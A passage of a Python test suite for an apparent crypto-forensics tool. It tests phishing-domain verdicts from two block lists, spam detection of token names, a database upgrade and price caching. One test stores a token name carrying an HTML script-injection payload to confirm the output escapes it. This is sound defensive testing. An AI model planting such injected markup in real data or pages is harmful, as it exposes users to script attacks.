check("a ScamSniffer host under a MetaMask-allowlisted parent is disputed too",
      v189("a.safe.x.app")[0] == "disputed" and v189("safe.x.app")[0] == "allowlisted")
check("Cyrillic letters spelling a disputed site are a look-alike of it",
      v189("оpensea.io")[:2] == ("lookalike", "opensea.io") and "look-alike letters" in v189("оpensea.io")[2])
check("look-alikes still come from MetaMask's targets", v189("opensea.xyz")[:2] == ("lookalike", "opensea.io"))
check("with both lists an unlisted domain says the lists and ScamSniffer's 7-day lag",
      v189("example-unknown.xyz")[2] == "not on the lists (a site missing from them may still be phishing; "
                                        "ScamSniffer's public list lags by 7 days)", v189("example-unknown.xyz")[2])
check("each list's age is said when over 30 days",
      dom187.check("claim-x.app", today=dt175.date(2026, 12, 28))["text"].endswith(
          "; MetaMask eth-phishing-detect list is 31 days old; ScamSniffer list is 31 days old"))
j189 = json173.loads(Runner176().invoke(cli176.app, ["domain", "check", "claim-x.app", "opensea.io", "--json"]).output)
check("domain check --json lists both sources and, per result, the lists that matched",
      [s["source"] for s in j189["sources"]] == list(dom187.ORDER) and j189["sources"][1]["licence"] == "GPL-3.0"
      and [x["source"] for x in j189["results"][0]["listed_by"]] == list(dom187.ORDER)
      and j189["results"][1]["verdict"] == "disputed" and j189["results"][1]["source"] == "ScamSniffer",
      str(j189)[:400])
t189 = " ".join(Runner176().invoke(cli176.app, ["domain", "check", "opensea.io"]).output.split())
check("domain check text shows a disputed site", "opensea.io listed as phishing by ScamSniffer" in t189, t189)
c189 = sqlite187.connect(bulk187.DB_PATH)
c189.execute("DELETE FROM phishing_domains WHERE source = ?", (dom187.SOURCE,))
c189.execute("DELETE FROM phishing_sources WHERE source = ?", (dom187.SOURCE,))
c189.commit(); c189.close()
dom187._reset()
check("with only ScamSniffer stored, a blocked host names it and an unlisted one says MetaMask's list is missing",
      v189("airdrop-y.pages.dev")[0] == "blocked" and v189("opensea.io")[0] == "blocked"
      and "not on the ScamSniffer list" in v189("example-unknown.xyz")[2]
      and "MetaMask eth-phishing-detect list not downloaded: run chainrecon update-labels" in v189("example-unknown.xyz")[2],
      str((v189("opensea.io"), v189("example-unknown.xyz"))))

section("190. Token names and case notes with two lists: ScamSniffer-only junk named, disputed never junk, case ranks disputed (add-scamsniffer-domains 2.2)")
drop187()
dom187.store(dom173.parse(cfg173(["usdtunlock.com"], allow=["opensea.io", "metamask.com", "safe-mm.dev"], fuzzy=["opensea.io"])),
             "2026-11-27")
dom187.store(dom187.parse_hosts(ss187(["xyz-airdrop.dev", "usdtunlock.com", "metamask.com", "claim-z.app", "safe-mm.dev"])),
             "2026-11-27", source=dom187.SS_SOURCE)
J190 = "0x" + "90" * 20
check("a ScamSniffer-only domain with an unknown TLD hides the token, naming ScamSniffer",
      spam177.verdict("eth", J190, "claim at xyz-airdrop.dev") ==
      "link to a known phishing domain in its name (xyz-airdrop.dev, ScamSniffer)",
      str(spam177.verdict("eth", J190, "claim at xyz-airdrop.dev")))
check("link bait on both lists names both",
      spam177.verdict("eth", J190, "USDT - usdtunlock.com") ==
      "link in its name (usdtunlock.com) — known phishing domain (MetaMask eth-phishing-detect, ScamSniffer)",
      str(spam177.verdict("eth", J190, "USDT - usdtunlock.com")))
check("a disputed domain does not make a token junk by itself",
      dom187.check("metamask.com")["verdict"] == "disputed" and spam177.verdict("eth", J190, "MM", "see safe-mm.dev") is None
      and dom187.flagged_in("see safe-mm.dev", lookalikes=True) is None)
case178.new("ss190")
case178.note("ss190", "victim saw metamask.com, then example-unknown.xyz, then claim-z.app/airdrop and opensea.xyz")
dd190 = dom187.case_domains(case178.load("ss190"))
check("case domains: blocked, look-alike, disputed, unlisted; each with the lists that matched",
      [(r["domain"], r["verdict"]) for r in dd190["domains"]] ==
      [("claim-z.app/airdrop", "blocked"), ("opensea.xyz", "lookalike"), ("metamask.com", "disputed"),
       ("example-unknown.xyz", "unlisted")]
      and [x["source"] for x in dd190["domains"][0]["listed_by"]] == [dom187.SS_SOURCE]
      and [s["title"] for s in dd190["sources"]] == ["MetaMask eth-phishing-detect", "ScamSniffer"], str(dd190)[:500])
show190 = " ".join(Runner178().invoke(cli178.app, ["case", "show", "ss190"]).output.split())
check("case show names ScamSniffer and the dispute", "(ScamSniffer, downloaded" in show190
      and "listed as phishing by" in show190 and "allowlisted by" in show190, show190[-700:])
fd190 = casefile178.collect("ss190")
html190 = casefile178.render_html(fd190, json173.dumps(fd190), "0" * 64, "ss190-case.json")
sect190 = html190.split("<h2>Domains in notes</h2>", 1)[-1].split("<h2>", 1)[0]
check("the case file names both lists with licences and the 7-day lag, and links no domain",
      "ScamSniffer (downloaded 2026-11-27, licence GPL-3.0)" in sect190 and "DBAD-1.2" in sect190
      and "lags by 7 days" in sect190 and "<a " not in sect190, sect190[:500])
check("the case JSON carries listed_by and both sources",
      fd190["domains"]["domains"][2]["listed_by"][0]["title"] == "ScamSniffer" and len(fd190["domains"]["sources"]) == 2)
check("the PDF case file renders", casefile178.render_pdf(fd190)[:4] == b"%PDF")
drop187()

# ---------------------------------------------------------------- keep-token-names
section("191. Token names: table token_meta; upgrade to version 15 makes stored token histories stale and read from the top, deleting nothing (keep-token-names 1.1)")
from chainrecon import store as store191
import sqlite3 as sqlite191
real191 = store191.DB_PATH
dir191 = Path(tempfile.mkdtemp())
try:
    store191.DB_PATH = dir191 / "new.sqlite"
    c191 = store191._conn()
    sql191 = (c191.execute("SELECT sql FROM sqlite_master WHERE name='token_meta'").fetchone() or [""])[0]
    pk191 = [r[1] for r in sorted(c191.execute("PRAGMA table_info(token_meta)"), key=lambda r: r[5]) if r[5]]
    ver191 = c191.execute("PRAGMA user_version").fetchone()[0]
    c191.close()
    check("a new store has token_meta keyed by (chain, contract), WITHOUT ROWID, at version 15 or later",
          pk191 == ["chain", "contract"] and "WITHOUT ROWID" in sql191 and ver191 >= 15, str((pk191, ver191)))
    # a version-14 store with token rows and fetch records (native and token)
    store191.DB_PATH = dir191 / "v14.sqlite"
    c191 = store191._conn()
    c191.execute("DROP TABLE token_meta")
    c191.executemany("INSERT INTO transfers(id,chain,tx_hash,from_addr,to_addr,value,symbol,contract,ts) VALUES (?,?,?,?,?,?,?,?,?)",
                     [(f"id{i}", "eth", f"0x{i:064x}", "0xa", "0xb", 1.0, "USDT" if i else "ETH",
                       ("0x" + "c1" * 20) if i else "", 1_700_000_000 + i) for i in range(4)])
    c191.executemany("INSERT INTO fetched(chain,address,asset,fetched_at,rows,complete,newest_block,oldest_block,newest_ts) "
                     "VALUES (?,?,?,?,?,?,?,?,?)",
                     [("eth", "0xa", "", 1_800_000_000, 1, 1, 500, 100, None),
                      ("eth", "0xa", "*", 1_800_000_000, 3, 1, 500, 100, None),
                      ("tron", "TA", "*", 1_800_000_000, 2, 0, None, None, 1_700_000_000_000)])
    c191.execute("PRAGMA user_version=14")
    c191.commit(); c191.close()
    c191 = store191._conn()
    ver191b = c191.execute("PRAGMA user_version").fetchone()[0]
    rows191 = c191.execute("SELECT COUNT(*) FROM transfers").fetchone()[0]
    rec191 = c191.execute("SELECT chain, asset, fetched_at, newest_block, newest_ts, oldest_block, rows "
                          "FROM fetched ORDER BY chain, asset").fetchall()
    has191 = c191.execute("SELECT COUNT(*) FROM sqlite_master WHERE name='token_meta'").fetchone()[0]
    c191.close()
    check("the version-14 store opens as version 15 or later with token_meta and every transfer kept",
          ver191b >= 15 and rows191 == 4 and has191 == 1, str((ver191b, rows191, has191)))
    check("token fetch records are stale and read from the top; the native record is untouched",
          rec191 == [("eth", "", 1_800_000_000, 500, None, 100, 1), ("eth", "*", 0, None, None, 100, 3),
                     ("tron", "*", 0, None, None, None, 2)], str(rec191))
    check("a stale upgraded record is not fresh, but its rows are still there for --offline",
          not store191.is_fresh("eth", "0xa", "*") and len(store191.load("eth", "0xa", "*")) == 3
          and store191.history("eth", "0xa", "*")["newest_block"] is None)
    store191._conn().close()
    check("the next open changes nothing", store191.history("eth", "0xa", "")["fetched_at"] == 1_800_000_000)
finally:
    store191.DB_PATH = real191

section("192. Token names are written per contract by store.save: latest non-empty name wins, an empty one never erases, only a flagging source sets the flag, names cut at 1,000 (keep-token-names 1.2)")
real192 = store191.DB_PATH
try:
    store191.DB_PATH = dir191 / "meta.sqlite"
    K192, T192, J192 = "0x" + "c2" * 20, "0x" + "c3" * 20, "EQJettonMaster192"
    def row192(i, con, sym, **kw):
        return {"from": "0xa", "to": "0xb", "value": 1.0 + i, "timestamp": 1_700_000_000 + i,
                "hash": f"0x{i:064x}", "symbol": sym, "contract": con, **kw}
    store191.save("eth", "0xb", [row192(1, K192, "USDT", name="Visit usdtunlock.com to claim"),
                                 row192(2, K192, "USDT", name="Visit usdtunlock.com to claim"),
                                 row192(3, T192, "AAA", name=""),
                                 row192(4, "", "ETH")], "*")
    store191.save("ton", "UQb", [row192(5, J192, "TON", name="Toncoin", flagged=True)], "*")
    def meta192():
        c = sqlite191.connect(store191.DB_PATH)
        try:
            return {(ch, con): (n, f) for ch, con, n, f in
                    c.execute("SELECT chain, contract, name, flagged FROM token_meta ORDER BY chain, contract")}
        finally:
            c.close()
    m192 = meta192()
    check("one row per contract with a name or a flag; no row for a nameless contract or a native coin",
          m192 == {("eth", K192): ("Visit usdtunlock.com to claim", None), ("ton", J192.lower()): ("Toncoin", 1)}, str(m192))
    store191.save("eth", "0xc", [row192(6, K192.upper().replace("0X", "0x"), "USDT", name="")], "*")
    check("an empty name from a later read does not erase the stored one (contract matched lower-case)",
          meta192()[("eth", K192)][0] == "Visit usdtunlock.com to claim", str(meta192()))
    store191.save("eth", "0xc", [row192(7, K192, "USDT", name="USDT claim at usdt-gift.dev")], "*")
    check("a later non-empty name replaces it", meta192()[("eth", K192)][0] == "USDT claim at usdt-gift.dev")
    store191.save("ton", "UQc", [row192(8, J192, "TON", name="Toncoin")], "*")
    check("a read without a flag keeps the stored TON flag", meta192()[("ton", J192.lower())][1] == 1)
    store191.save("ton", "UQc", [row192(9, J192, "TON", name="Toncoin", flagged=False)], "*")
    check("a TON read that says 'not flagged' clears it", meta192()[("ton", J192.lower())][1] == 0)
    store191.save("eth", "0xd", [row192(10, T192, "AAA", name="x" * 5000)], "*")
    check("a 5,000-character name is stored as 1,000", len(meta192()[("eth", T192)][0]) == 1000)
finally:
    store191.DB_PATH = real192

section("193. Stored reads return token names and scam flags: every load form, native rows without, one read names other addresses' rows (keep-token-names 1.3)")
real193 = store191.DB_PATH
try:
    store191.DB_PATH = dir191 / "meta.sqlite"          # the store section 192 wrote
    all193 = store191.load("eth", "0xb", "*")
    one193 = store191.load("eth", "0xb", K192.upper().replace("0X", "0x"))
    check("an all-token read carries the stored name per contract, whatever case the row's contract has",
          {(r["contract"].lower(), r.get("name")) for r in all193} ==
          {(K192, "USDT claim at usdt-gift.dev"), (T192, "x" * 1000)} and len(all193) == 6,
          str([(r["contract"], r.get("name", "")[:30]) for r in all193]))
    check("a one-contract read carries it too, whatever the case of the contract asked for",
          len(one193) == 4 and all(r["name"] == "USDT claim at usdt-gift.dev" for r in one193), str(one193)[:300])
    nat193 = store191.load("eth", "0xb", "", native_symbol="ETH")
    check("a native row carries neither a name nor a flag",
          len(nat193) == 1 and "name" not in nat193[0] and "flagged" not in nat193[0], str(nat193))
    store191.save("eth", "0xf", [dict(row192(12, K192, "USDT", name=""), **{"from": "0xe", "to": "0xf"})], "*")
    check("a nameless row stored for another address reads back with the name another read gave the contract",
          store191.load("eth", "0xf", "*")[0].get("name") == "USDT claim at usdt-gift.dev",
          str(store191.load("eth", "0xf", "*")))
    ton193 = store191.load("ton", "0xb", "*")
    check("a cleared TON flag reads back as no flag; a set one as flagged=True",
          "flagged" not in ton193[0] and ton193[0]["name"] == "Toncoin", str(ton193))
    store191.save("ton", "UQd", [row192(11, J192, "TON", name="Toncoin", flagged=True)], "*")
    check("a flagged jetton reads back flagged, also on the other address holding it",
          store191.load("ton", "0xb", "*")[0].get("flagged") is True)
    c193 = sqlite191.connect(store191.DB_PATH)
    plan193 = " ".join(r[-1] for r in c193.execute(
        "EXPLAIN QUERY PLAN SELECT m.name FROM transfers t LEFT JOIN token_meta m ON m.chain=t.chain "
        "AND m.contract=lower(t.contract) WHERE t.chain=? AND t.to_addr=?", ("eth", "0xb")))
    c193.close()
    check("the join looks names up by token_meta's primary key", "SEARCH m USING PRIMARY KEY" in plan193, plan193)
finally:
    store191.DB_PATH = real193

section("194. One junk verdict per token on every read path: network, store within 24 hours, --offline, the stored part of an extended read; step trace, drain, paging counter, TON flag (keep-token-names 2.1)")
from chainrecon import steptrace as steptrace194, drain as drain194, spam as spammod194
real194 = store.DB_PATH
saved194 = (es73.get_token_txs, es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE,
            chains.FORCE_FRESH, chains.HISTORY_PAGES, prices73.native_price, dict(chains._READS))
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr194-")) / "transfers.sqlite"
SEED194 = "0x" + "e9" * 20
LINK194, WORD194 = "0x" + "b1" * 20, "0x" + "b2" * 20
HIST194 = [tok83(i, "0x" + "d1" * 20, SEED194, 500, 100 + i) for i in range(3)]                       # real USDT
HIST194 += [tok83(10 + i, "0x" + "d2" * 20, SEED194, 1000, 200 + i, contract=LINK194, symbol="GIFT",
                  name="Visit usdtunlock.com to claim", dec=18) for i in range(3)]
HIST194 += [tok83(20 + i, "0x" + "d3" * 20, SEED194, 1000, 300 + i, contract=WORD194, symbol="RWD",
                  name="Reward voucher", dec=18) for i in range(3)]
def spam194():
    return {h["contract"]: h["spam"] for h in chains.token_holdings(SEED194, "eth")}
try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = True, False, False, 5
    chains._READS.clear()
    prices73.native_price = lambda chain: None
    es73.get_txs, es73.get_internal_txs = server75([], []), no_internal73
    es73.get_token_txs = server83(HIST194, [])
    net194 = spam194()
    check("from the network: the link-bait and bait-word tokens are junk, USDT is not",
          (net194.get(LINK194) or "").startswith("link in its name (usdtunlock.com)")
          and net194.get(WORD194) == "bait word in its name (Reward)" and net194.get(USDT83) is None, str(net194))
    es73.get_token_txs = es73.get_txs = es73.get_internal_txs = dead75
    check("from the store within 24 hours: the same verdicts, no request", spam194() == net194, str(spam194()))
    chains.OFFLINE = True
    age75(2 * 86400)
    check("--offline on an aged record: the same verdicts, no request", spam194() == net194, str(spam194()))
    stored194 = store.load("eth", SEED194, "*")
    chains.OFFLINE = False
    NEW194 = [tok83(40, "0x" + "d1" * 20, SEED194, 7, 900)]
    calls194 = []
    es73.get_token_txs = server83(HIST194 + NEW194, calls194)
    es73.get_txs, es73.get_internal_txs = server75([], []), no_internal73
    ext194 = spam194()
    check("an extended read (only blocks from the stored newest on): stored junk keeps its verdict",
          calls194 and calls194[0]["startblock"] == 302 and ext194 == net194, str((calls194[:1], ext194)))
    rows194 = [dict(r, direction="in", counterparty=r["from"]) for r in stored194]
    steptrace194.classify(rows194, "eth")
    check("step trace: stored rows of both junk tokens are fake_token, USDT rows are not",
          {(r["contract"], r["noise"]) for r in rows194} ==
          {(LINK194, "fake_token"), (WORD194, "fake_token"), (USDT83, None)}, str({(r["contract"], r["noise"]) for r in rows194}))
    chains.OFFLINE = True
    dr194 = drain194._history(SEED194, "eth", 1000)
    chains.OFFLINE = False
    check("drain: stored junk rows are left out, USDT rows kept",
          {r.get("contract") for r in dr194} == {USDT83}, str({r.get("contract") for r in dr194}))
    counts194 = chains._token_counter(SEED194, "eth")
    check("paging counter: stored junk rows do not count toward --limit, USDT rows do",
          [counts194(r) for r in stored194 if r["contract"] != USDT83] == [False] * 6
          and all(counts194(r) for r in stored194 if r["contract"] == USDT83))
    store.save("tron", "TVictim194", [{"from": "TSpam194", "to": "TVictim194", "value": 5.0, "timestamp": 1_700_000_000,
                                      "hash": "h194", "symbol": "USDT", "contract": "tbait194",
                                      "name": "USDT airdrop claim"}], "*")
    tr194 = store.load("tron", "TVictim194", "*")[0]
    check("TRC-20: a stored row keeps its name and is junk by it",
          spammod194.verdict("tron", tr194["contract"], tr194["symbol"], tr194.get("name", ""),
                                       bool(tr194.get("flagged"))) == "bait word in its name (airdrop)", str(tr194))
    store.save("ton", "UQVictim194", [{"from": "UQSpam194", "to": "UQVictim194", "value": 1.0, "timestamp": 1_700_000_000,
                                       "hash": "t194", "symbol": "JET", "contract": "EQScam194", "name": "Jetton",
                                       "flagged": True}], "*")
    ton194 = store.load("ton", "UQVictim194", "*")[0]
    check("TON: a jetton the indexer flagged is junk when read from the store",
          spammod194.verdict("ton", ton194["contract"], ton194["symbol"], ton194.get("name", ""), bool(ton194.get("flagged")))
          == "flagged as scam by the indexer", str(ton194))
finally:
    store.DB_PATH = real194
    (es73.get_token_txs, es73.get_txs, es73.get_internal_txs, chains.USE_STORE, chains.OFFLINE,
     chains.FORCE_FRESH, chains.HISTORY_PAGES, prices73.native_price, reads194) = saved194
    chains._READS.clear(); chains._READS.update(reads194)

section("195. A stored token name stays untrusted text: `tokens --all` from the store prints the symbol literally, names the matched domain, shows no markup of the name (keep-token-names 2.2)")
real195 = store.DB_PATH
saved195 = (chains.USE_STORE, chains.OFFLINE, dict(chains._READS))
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr195-")) / "transfers.sqlite"
SEED195, BAIT195 = "0x" + "e8" * 20, "0x" + "b8" * 20
try:
    chains.USE_STORE, chains.OFFLINE = True, True
    chains._READS.clear()
    store.save("eth", SEED195, [{"from": "0x" + "d8" * 20, "to": SEED195, "value": 1000.0, "timestamp": 1_700_000_000,
                                 "hash": "0x" + "95" * 32, "symbol": "[b]GIFT", "contract": BAIT195,
                                 "name": "<img src=x onerror=alert(1)> [red]claim[/red] at evil-bait.com"}], "*")
    hidden195 = " ".join(Runner178().invoke(cli178.app, ["tokens", SEED195, "--chain", "eth"],
                                            env={"COLUMNS": "200"}).output.split())
    all195 = " ".join(Runner178().invoke(cli178.app, ["tokens", SEED195, "--chain", "eth", "--all"],
                                         env={"COLUMNS": "200"}).output.split())
    check("without --all the stored junk token is hidden", "1 spam or counterfeit token(s) hidden" in hidden195, hidden195[-300:])
    check("--all: the symbol is printed literally, the reason names the domain, no markup of the name appears",
          "[b]GIFT" in all195 and "link in its name (evil-bait.com)" in all195
          and "<img" not in all195 and "[red]" not in all195 and "onerror" not in all195, all195[-400:])
finally:
    store.DB_PATH = real195
    chains.USE_STORE, chains.OFFLINE, reads195 = saved195
    chains._READS.clear(); chains._READS.update(reads195)

# ---------------------------------------------------------------- prices
section("196. Prices go through the HTTP cache: one entry per coin, --fresh, errors not cached, no request offline, a reason for each unknown price; tokens from DefiLlama (fix-offline-prices 1.1-1.3, 2.4)")
import time as time196
import requests as requests196
from chainrecon import prices as prices196, chains as chains196
from chainrecon.fetchers import http as http196


class Resp196:
    def __init__(self, status=200, body=None, headers=None):
        self.status_code, self._body, self.headers = status, body, headers or {}

    def json(self):
        if isinstance(self._body, Exception):
            raise self._body
        return self._body

    def raise_for_status(self):
        if self.status_code >= 400:
            raise requests196.HTTPError(f"{self.status_code}", response=self)


CALLS196 = []


def stub196(answer):
    def get(url, params=None, timeout=None, headers=None):
        CALLS196.append((url, dict(params or {})))
        r = answer(url, params or {})
        if isinstance(r, Exception):
            raise r
        return r
    return get


def llama196(prices_by_contract):
    """DefiLlama's answer shape: coins it knows, keyed '{chain}:{contract}'; others left out."""
    return Resp196(200, {"coins": {f"ethereum:{c}": {"price": v, "symbol": "X", "confidence": 0.99}
                                   for c, v in prices_by_contract.items()}})


def coins196(url):
    """The contracts in a DefiLlama request URL."""
    return [c.split(":", 1)[1] for c in url.rsplit("/", 1)[1].split(",")]


def fresh_process196():
    prices196._cache.clear()
    prices196.reset_status()


saved196 = (requests196.get, time196.sleep, dict(http196.MIN_INTERVAL), http196.FRESH,
            chains196.OFFLINE, chains196.FORCE_FRESH)
T196 = ["0x" + f"{i:02x}" * 20 for i in range(0x60, 0x66)]
try:
    http196.MIN_INTERVAL["api.coingecko.com"] = http196.MIN_INTERVAL["coins.llama.fi"] = 0
    time196.sleep = lambda s: None
    chains196.OFFLINE = chains196.FORCE_FRESH = False
    http196.FRESH = False
    fresh_process196()
    requests196.get = stub196(lambda u, p: Resp196(200, {"litecoin": {"usd": 80.5}}))
    first = prices196.native_price("ltc")
    fresh_process196()                      # a new process: the in-memory cache is gone
    second = prices196.native_price("ltc")
    check("a native price is cached in cache.sqlite: a new process asks no second time",
          first == 80.5 and second == 80.5 and len(CALLS196) == 1, CALLS196)
    check("the request goes to api.coingecko.com and carries only the coin id",
          CALLS196[0][0] == "https://api.coingecko.com/api/v3/simple/price"
          and CALLS196[0][1] == {"ids": "litecoin", "vs_currencies": "usd"}, CALLS196)
    chains196.FORCE_FRESH = True
    fresh_process196()
    requests196.get = stub196(lambda u, p: Resp196(200, {"litecoin": {"usd": 81.0}}))
    check("--fresh asks again and stores the new price",
          prices196.native_price("ltc") == 81.0 and len(CALLS196) == 2, CALLS196)
    chains196.FORCE_FRESH = False
    fresh_process196()
    check("... and the stored price is the new one", prices196.native_price("ltc") == 81.0 and len(CALLS196) == 2)

    CALLS196.clear(); fresh_process196()
    requests196.get = stub196(lambda u, p: Resp196(502, {"error": "bad gateway"}))
    bad = prices196.token_price(T196[0], "eth", "AAA")
    check("a token price is asked from DefiLlama as ethereum:{contract}, nothing else in the request",
          CALLS196[0] == (f"https://coins.llama.fi/prices/current/ethereum:{T196[0]}", {}), CALLS196)
    check("an HTTP 502 gives an unknown price with a reason naming DefiLlama and the status, not the URL",
          bad is None and prices196.token_reason("eth", T196[0]) == ("failed", "price lookup failed (DefiLlama HTTP 502)"),
          prices196.token_reason("eth", T196[0]))
    check("... and no second request in the same command", prices196.token_price(T196[1], "eth", "BBB") is None
          and len(CALLS196) == 1 and prices196.token_reason("eth", T196[1])[0] == "failed", CALLS196)
    fresh_process196()
    requests196.get = stub196(lambda u, p: llama196({T196[0]: 2.5}))
    check("the failed answer was not cached: the next command asks again",
          prices196.token_price(T196[0], "eth", "AAA") == 2.5, CALLS196[-1:])
    CALLS196.clear(); fresh_process196()
    requests196.get = stub196(lambda u, p: llama196({}))
    check("an answer without a price is cached as no price, with its reason",
          prices196.token_price(T196[2], "eth", "CCC") is None
          and prices196.token_reason("eth", T196[2]) == ("no_price", "DefiLlama has no price"))
    fresh_process196()
    check("... and not asked again within the hour", prices196.token_price(T196[2], "eth", "CCC") is None
          and len(CALLS196) == 1 and prices196.token_reason("eth", T196[2])[0] == "no_price", CALLS196)
    CALLS196.clear(); fresh_process196()
    requests196.get = stub196(lambda u, p: Resp196(429, {}, {"Retry-After": "1"}))
    prices196.native_price("doge")
    check("a rate limit after the retries is said as such",
          prices196.native_reason("doge") == ("failed", "price lookup failed (CoinGecko rate limit)")
          and prices196.price_note("doge") == "USD not shown: price lookup failed (CoinGecko rate limit)",
          prices196.native_reason("doge"))
    fresh_process196()
    requests196.get = stub196(lambda u, p: requests196.ConnectionError("no route"))
    prices196.native_price("doge")
    check("no connection is said as CoinGecko unreachable",
          prices196.native_reason("doge") == ("failed", "price lookup failed (CoinGecko unreachable)"))

    # offline: a request would fail the test
    CALLS196.clear(); fresh_process196()
    requests196.get = stub196(lambda u, p: Resp196(200, {}))
    old = int(time196.time()) - 3 * 86400
    http196.cache_put(prices196._token_key("eth", T196[3]), {"usd": 7.0})
    conn = http196._db(); conn.execute("UPDATE cache SET ts=? WHERE key=?", (old, prices196._token_key("eth", T196[3])))
    conn.commit(); conn.close()
    chains196.OFFLINE = True
    got = prices196.token_prices([{"contract": T196[3], "symbol": "DDD"}, {"contract": T196[4], "symbol": "EEE"}], "eth")
    check("offline: a three-day-old cached price is used, an uncached one is unknown, and nothing is requested",
          got == {T196[3]: 7.0, T196[4]: None} and CALLS196 == [], (got, CALLS196))
    check("... the unknown one says it was not fetched offline, the oldest cached time is kept",
          prices196.token_reason("eth", T196[4]) == ("offline", "not fetched, working offline")
          and prices196.oldest_cached() == old)
    prices196.native_price("sol")
    check("offline: an uncached native price makes no request and gives the offline note",
          CALLS196 == [] and prices196.price_note("sol") == "USD not shown: prices not fetched (working offline)")
    chains196.FORCE_FRESH = http196.FRESH = True
    fresh_process196()
    check("--offline with --fresh still requests nothing and reads the cache",
          prices196.token_price(T196[3], "eth", "DDD") == 7.0 and prices196.native_price("sol") is None
          and CALLS196 == [], CALLS196)
    check("a real stablecoin is $1 offline too, a fake one is not",
          prices196.token_price(assets.resolve_asset("usdt", "eth")["contract"], "eth", "USDT") == 1.0
          and prices196.token_price(T196[5], "eth", "USDT") is None and CALLS196 == [])
finally:
    (requests196.get, time196.sleep, mi196, http196.FRESH, chains196.OFFLINE, chains196.FORCE_FRESH) = saved196
    http196.MIN_INTERVAL.clear(); http196.MIN_INTERVAL.update(mi196)
    fresh_process196()

section("197. Token prices in batches of 100, capped at 2,000, refused batches split, no request after a rate limit; the tokens table says why a price is missing (fix-offline-prices 2.1-2.2)")
from rich.console import Console as Console197
import io as io197
from chainrecon import render as render197


def tok197(n, start=0):
    return ["0x" + f"{i:040x}" for i in range(0xa1970000 + start, 0xa1970000 + start + n)]


def priced197(u, p):
    return llama196({c: 1.5 for c in coins196(u)})


def table197(held, chain="eth"):
    c = Console197(record=True, width=200, file=io197.StringIO())
    c.print(render197.holdings_table("0x" + "a1" * 20, chain, held))
    return " ".join(c.export_text().split())


saved197 = (requests196.get, time196.sleep, dict(http196.MIN_INTERVAL), http196.FRESH,
            chains196.OFFLINE, chains196.FORCE_FRESH, prices196.TOKEN_PRICE_CAP)
try:
    http196.MIN_INTERVAL["api.coingecko.com"] = http196.MIN_INTERVAL["coins.llama.fi"] = 0
    time196.sleep = lambda s: None
    chains196.OFFLINE = chains196.FORCE_FRESH = http196.FRESH = False
    CALLS196.clear(); fresh_process196()
    requests196.get = stub196(priced197)
    a197 = tok197(250)
    got = prices196.token_prices([{"contract": c, "symbol": "X"} for c in a197], "eth")
    check("250 uncached tokens: 3 requests of at most 100 contracts, all priced",
          len(CALLS196) == 3 and max(len(coins196(u)) for u, _ in CALLS196) == 100
          and all(got[c] == 1.5 for c in a197), len(CALLS196))
    CALLS196.clear(); fresh_process196()
    b197 = a197[:150] + tok197(100, 1000)
    got = prices196.token_prices([{"contract": c, "symbol": "X"} for c in b197], "eth")
    check("150 cached and 100 new: one request, for the new ones only",
          len(CALLS196) == 1 and len(coins196(CALLS196[0][0])) == 100
          and a197[0] not in CALLS196[0][0], len(CALLS196))
    CALLS196.clear(); fresh_process196()

    def picky197(u, p):
        n = len(coins196(u))
        return Resp196(400, {"message": "too many"}) if n > 10 else priced197(u, p)
    requests196.get = stub196(picky197)
    c197 = tok197(40, 2000)
    got = prices196.token_prices([{"contract": c, "symbol": "X"} for c in c197], "eth")
    check("a batch refused above 10 contracts is split until it is accepted, every token priced",
          all(got[c] == 1.5 for c in c197), sum(1 for v in got.values() if v is None))
    CALLS196.clear(); fresh_process196()

    CALLS196.clear(); fresh_process196()
    WTRX197 = "TNUC9Qb1rRpS5CbWLmNMxXBjyFoydXjWFR"
    requests196.get = stub196(lambda u, p: Resp196(200, {"coins": {"tron:" + WTRX197.lower(): {"price": 0.3}}}))
    got = prices196.token_price(WTRX197, "tron", "WTRX")
    check("a Tron token is sent as stored (base58 is case-sensitive) and its answer matched whatever the case",
          got == 0.3 and CALLS196[-1][0].endswith("/tron:" + WTRX197), CALLS196[-1:])
    CALLS196.clear(); fresh_process196()
    got = prices196.token_price("0x" + "77" * 20, "doge", "X")
    check("a chain DefiLlama is not asked for gets no token price and no request",
          got is None and CALLS196 == [] and prices196.token_reason("doge", "0x" + "77" * 20)[0] == "no_price")
    CALLS196.clear(); fresh_process196()
    prices196.TOKEN_PRICE_CAP = 20
    requests196.get = stub196(priced197)
    d197 = tok197(25, 3000)
    got = prices196.token_prices([{"contract": c, "symbol": "X"} for c in d197], "eth")
    check("over the cap: the first ones are priced, the last 5 are not and are not asked",
          [got[c] for c in d197[20:]] == [None] * 5 and all(got[c] == 1.5 for c in d197[:20])
          and all(c not in CALLS196[0][0] for c in d197[20:])
          and prices196.token_reason("eth", d197[-1]) == ("over_cap", "over the 20-token cap"))
    prices196.TOKEN_PRICE_CAP = saved197[-1]
    CALLS196.clear(); fresh_process196()
    seq197 = iter([priced197, lambda u, p: Resp196(429, {}), lambda u, p: Resp196(429, {}),
                   lambda u, p: Resp196(429, {}), lambda u, p: Resp196(429, {})])
    requests196.get = stub196(lambda u, p: next(seq197)(u, p))
    e197 = tok197(300, 4000)
    got = prices196.token_prices([{"contract": c, "symbol": "X"} for c in e197], "eth")
    check("a rate limit on the second batch: no request for the third, those tokens said to have failed",
          len(CALLS196) == 1 + 4 and all(got[c] == 1.5 for c in e197[:100])
          and all(got[c] is None for c in e197[100:])
          and prices196.token_reason("eth", e197[-1]) == ("failed", "price lookup failed (DefiLlama rate limit)"),
          len(CALLS196))

    # the table, offline with nothing cached
    CALLS196.clear(); fresh_process196()
    chains196.OFFLINE = True
    f197 = tok197(3, 5000)
    held197 = [{"symbol": f"T{i}", "name": "", "contract": c, "net": 10.0, "txs": 1, "spam": None}
               for i, c in enumerate(f197)]
    held197.append({"symbol": "USDT", "name": "", "contract": assets.resolve_asset("usdt", "eth")["contract"],
                    "net": 4.0, "txs": 1, "spam": None})
    out = table197(held197)
    check("offline, nothing cached: no request, three tokens '—', the reason and the priced-only total said",
          CALLS196 == [] and "3 token(s) without a price: not fetched, working offline" in out
          and "Total (priced tokens)" in out and "$4.00" in out and "prices from local cache" not in out, out[-400:])
    fresh_process196()
    http196.cache_put(prices196._token_key("eth", f197[0]), {"usd": 2.0})
    conn = http196._db()
    conn.execute("UPDATE cache SET ts=? WHERE key=?", (1_795_000_000, prices196._token_key("eth", f197[0])))
